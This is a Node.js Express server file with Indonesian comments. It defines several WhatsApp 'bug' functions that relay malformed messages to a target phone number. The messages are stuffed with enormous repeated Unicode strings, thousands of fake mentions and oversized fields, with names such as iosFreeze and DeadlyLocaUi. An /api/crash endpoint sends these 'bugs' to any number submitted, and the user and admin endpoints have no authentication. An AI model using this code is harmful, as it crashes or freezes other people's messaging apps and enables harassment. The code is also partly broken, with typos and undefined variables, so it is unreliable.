const express = require("express");
const fs = require("fs");
const crypto = require("crypto");
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static("public"));

const loadUsers = () => JSON.parse(fs.readFileSync("./users.json", "utf8"));
const saveUsers = (data) => fs.writeFileSync("./users.json", JSON.stringify(data, null, 2));

app.post("/api/add-user", (req, res) => {
  const { phone, role } = req.body;
  const users = loadUsers();
  users.push({ phone, role });
  saveUsers(users);
  res.json({ success: true, message: "User added." });
});

app.post("/api/add-admin", (req, res) => {
  const { phone } = req.body;
  const users = loadUsers();
  users.push({ phone, role: "admin" });
  saveUsers(users);
  res.json({ success: true, message: "Admin added." });
});

app.post("/api/change-role", (req, res) => {
  const { phone, newRole } = req.body;
  const users = loadUsers();
  const user = users.find(u => u.phone === phone);
  if (user) {
    user.role = newRole;
    saveUsers(users);
    res.json({ success: true, message: "Role updated." });
  } else {
    res.status(404).json({ success: false, message: "User not found." });
  }
});

// TARO FUNCTIONMY
async function LocationDelayCore(target) {
  await sock.sendMessage(target, {
    ephemeralMessage: {
      message: {
        interactiveMessage: {
          header: {
            title: "IMPOSSIBLE",
            locationMessage: {
              degreesLatitude: 0,
              degreesLongtitude: 0,
            },
            hasMediaAttachment: true,
          },
          contextInfo: {
            participant: x,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1999 },
                () =>
                "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
              ),
            ],
          },
          body: {
            text: "i am tired...",
          },
          nativeFlowMessage: {
            messageParamsJson: "{}",
          },
        },
      },
    },
  }, { participant: { jid: target } });
}

async function DeadlyLocaUi(target) {
  for (let i = 0; i < 100; i++) {
    await sock.relayMessage(target, {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: {
              text: "𝗗𝗲𝗮𝗱𝗹𝘆𝗣𝗼𝗶𝘀𝗼𝗻𝗫",
            },
            nativeFlowMessage: {
              messageParamsJson: "{}",
              buttons: [
                {
                  name: "single_select",
                  buttonParamsJson: "",
                },
                {
                  name: "order_details",
                  buttonParamsJson: JSON.stringify({
                    status: true
                  })
                },
                {
                  name: "order_status",
                  buttonParamsJson: JSON.sfringify({
                    status: true,
                  })
                },
              ],
            },
          },
        },
      },
    },
    {
      participant: { jid: target },
    }
  );
  }
}


async function CardsCarousel(target) {
    try {
        const cards = Array.from({ length: 1000 }, () => ({
            body: proto.Message.InteractiveMessage.Body.fromObject({ text: "  Hi Xrelly :) " }),
            footer: proto.Message.InteractiveMessage.Footer.fromObject({ text: "ㅤHi Xrelly :)ㅤ" }),
            header: proto.Message.InteractiveMessage.Header.fromObject({
                title: 'Im So alone', // buat effect tambahin crash text kalau mau 
                hasMediaAttachment: true,
                imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
                    mimetype: "image/jpeg",
                    fileSha256: "dUyudXIGbZs+OZzlggB1HGvlkWgeIC56KyURc4QAmk4=",
                    fileLength: "10840",
                    height: 10,
                    width: 10,
                    mediaKey: "LGQCMuahimyiDF58ZSB/F05IzMAta3IeLDuTnLMyqPg=",
                    fileEncSha256: "G3ImtFedTV1S19/esIj+T5F+PuKQ963NAiWDZEn++2s=",
                    directPath: "/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0",
                    mediaKeyTimestamp: "1721344123",
                    jpegThumbnail: ""
                }
            }),
            nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({ buttons: [] })
        }));

        const death = Math.floor(Math.random() * 5000000) + "@s.whatsapp.net";

        const carousel = generateWAMessageFromContent(
            target, 
            {
                viewOnceMessage: {
                    message: {
                        messageContextInfo: {
                            deviceListMetadata: {},
                            deviceListMetadataVersion: 2
                        },
                        interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                            body: proto.Message.InteractiveMessage.Body.create({ 
                                text: `You, You Disappointed Me \n${"𑜦".repeat(1000)}:)\n\u0000` 
                            }),
                            footer: proto.Message.InteractiveMessage.Footer.create({ 
                                text: "`YT:` https://youtube.com/@YukinaHiiragiDevils" 
                            }),
                            header: proto.Message.InteractiveMessage.Header.create({ 
                                hasMediaAttachment: false 
                            }),
                            carouselMessage: proto.Message.InteractiveMessage.CarouselMessage.fromObject({ 
                                cards: cards 
                            }),
                            contextInfo: {
                                mentionedJid: [
                                    target,
                                    "0@s.whatsapp.net",
                                    ...Array.from({ length: 1900 }, () => 
                                        `1${Math.floor(Math.random() * 5000000)}@s.whatsapp.net`
                                ],
                                remoteJid: target,
                                participant: death,
                                stanzaId: "1234567890ABCDEF"
                            }
                        })
                    }
                }
            }, 
            { userJid: target }
        );

        await Yuukey.relayMessage(target, carousel.message, {
            messageId: carousel.key.id,
            participant: { jid: target }
        });

        console.log(`Arigatou, mina :) `);
        return { status: "success", messageId: carousel.key.id };
        
    } catch (err) {
        console.error("Error sending carousel:", err);
        return { 
            status: "error", 
            error: err.message,
            stack: err.stack 
        };
    }
}

async function iosFreeze(target, Ptcp = true) {
   let anjayalokmwkakaakak = "palabapakkau" + "ြ".repeat(25000) + "@1".repeat(60000);
   await iSreyy.relayMessage(target, {
         messages: {
            Exentedtextmesage: {
               message: {
                  documentMessage: {
                     url: 'https://mmg.whatsapp.net/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0&mms3=true',
                     mimetype: 'application/vnd.openxmlformats-officedocument.presentationml.presentation',
                     fileSha256: "ld5gnmaib+1mBCWrcNmekjB4fHhyjAPOHJ+UMD3uy4k=",
                     fileLength: "999999999",
                     pageCount: 0x9184e729fff,
                     mediaKey: "5c/W3BCWjPMFAUUxTSYtYPLWZGWuBV13mWOgQwNdFcg=",
                     fileName: "NtahMengapa..",
                     fileEncSha256: "pznYBS1N6gr9RZ66Fx7L3AyLIU2RY5LHCKhxXerJnwQ=",
                     directPath: '/v/t62.7119-24/30578306_700217212288855_4052360710634218370_n.enc?ccb=11-4&oh=01_Q5AaIOiF3XM9mua8OOS1yo77fFbI23Q8idCEzultKzKuLyZy&oe=66E74944&_nc_sid=5e03e0',
                     mediaKeyTimestamp: "1715880173",
                     contactVcard: true
                  },
                  title: "",
                  hasMediaAttachment: true
               },
               body: {
                  text: anjayalokmwkakaakak
               },
               nativeFlowMessage: {},
               contextInfo: {
                  mentionedJid: Array.from({ length: 5 }, () => "0@newsletter"),
          }
         }
      }
   }, { participant: { jid: mentionedJid, target } }, { messageId: null });
}

async function XProtexXCallV6(target) {
  let msg = await generateWAMessageFromContent(
    target,
    {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: "ꦾ".repeat(77777), 
              hasMediaAttachment: false,
            },
            body: {
              text: "⎋ 𝙓𝙋𝙧𝙤𝙩𝙚𝙭𝙂𝙡𝙤𝙬" +
              "ោ៝".repeat(25000) +
              "ꦾ".repeat(25000) +
              "@5".repeat(50000),
            },
            nativeFlowMessage: {
              messageParamsJson: "{".repeat(10000),
              buttons: [
                {
                  name: "single_select",
                  buttonParamJson: "",
                },
                {
                  name: "call_permission_request",
                  buttonParamJson: "",
                },
                {
                  name: "cta_url",
                  buttonParamJson: "",
                },
              ],
            },
          },
        },
      },
    },
    {}
  );

  await sock.relayMessage(target, msg.message, {
    participant: { jid: target },
    messageId: msg.key.id
  });
  console.log(chalk.red(`Succes Sending Bug To ${target}`));
}
//BATES FUNCTION 

app.post("/api/crash", async (req, res) => {
  const { target } = req.body;
  if (!target) {
    return res.status(400).json({ success: false, message: "Target number is required." });
  }

  try {
    await InvisibleHome(target, {}); // Dummy sock untuk testing lokal //InvisibleHome ubah ke nama asyn functionnya
    res.json({ success: true, message: `Bug terkirim ke ${target}` });
  } catch (err) {
    res.status(500).json({ success: false, message: "Gagal kirim bug", error: err.message });
  }
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
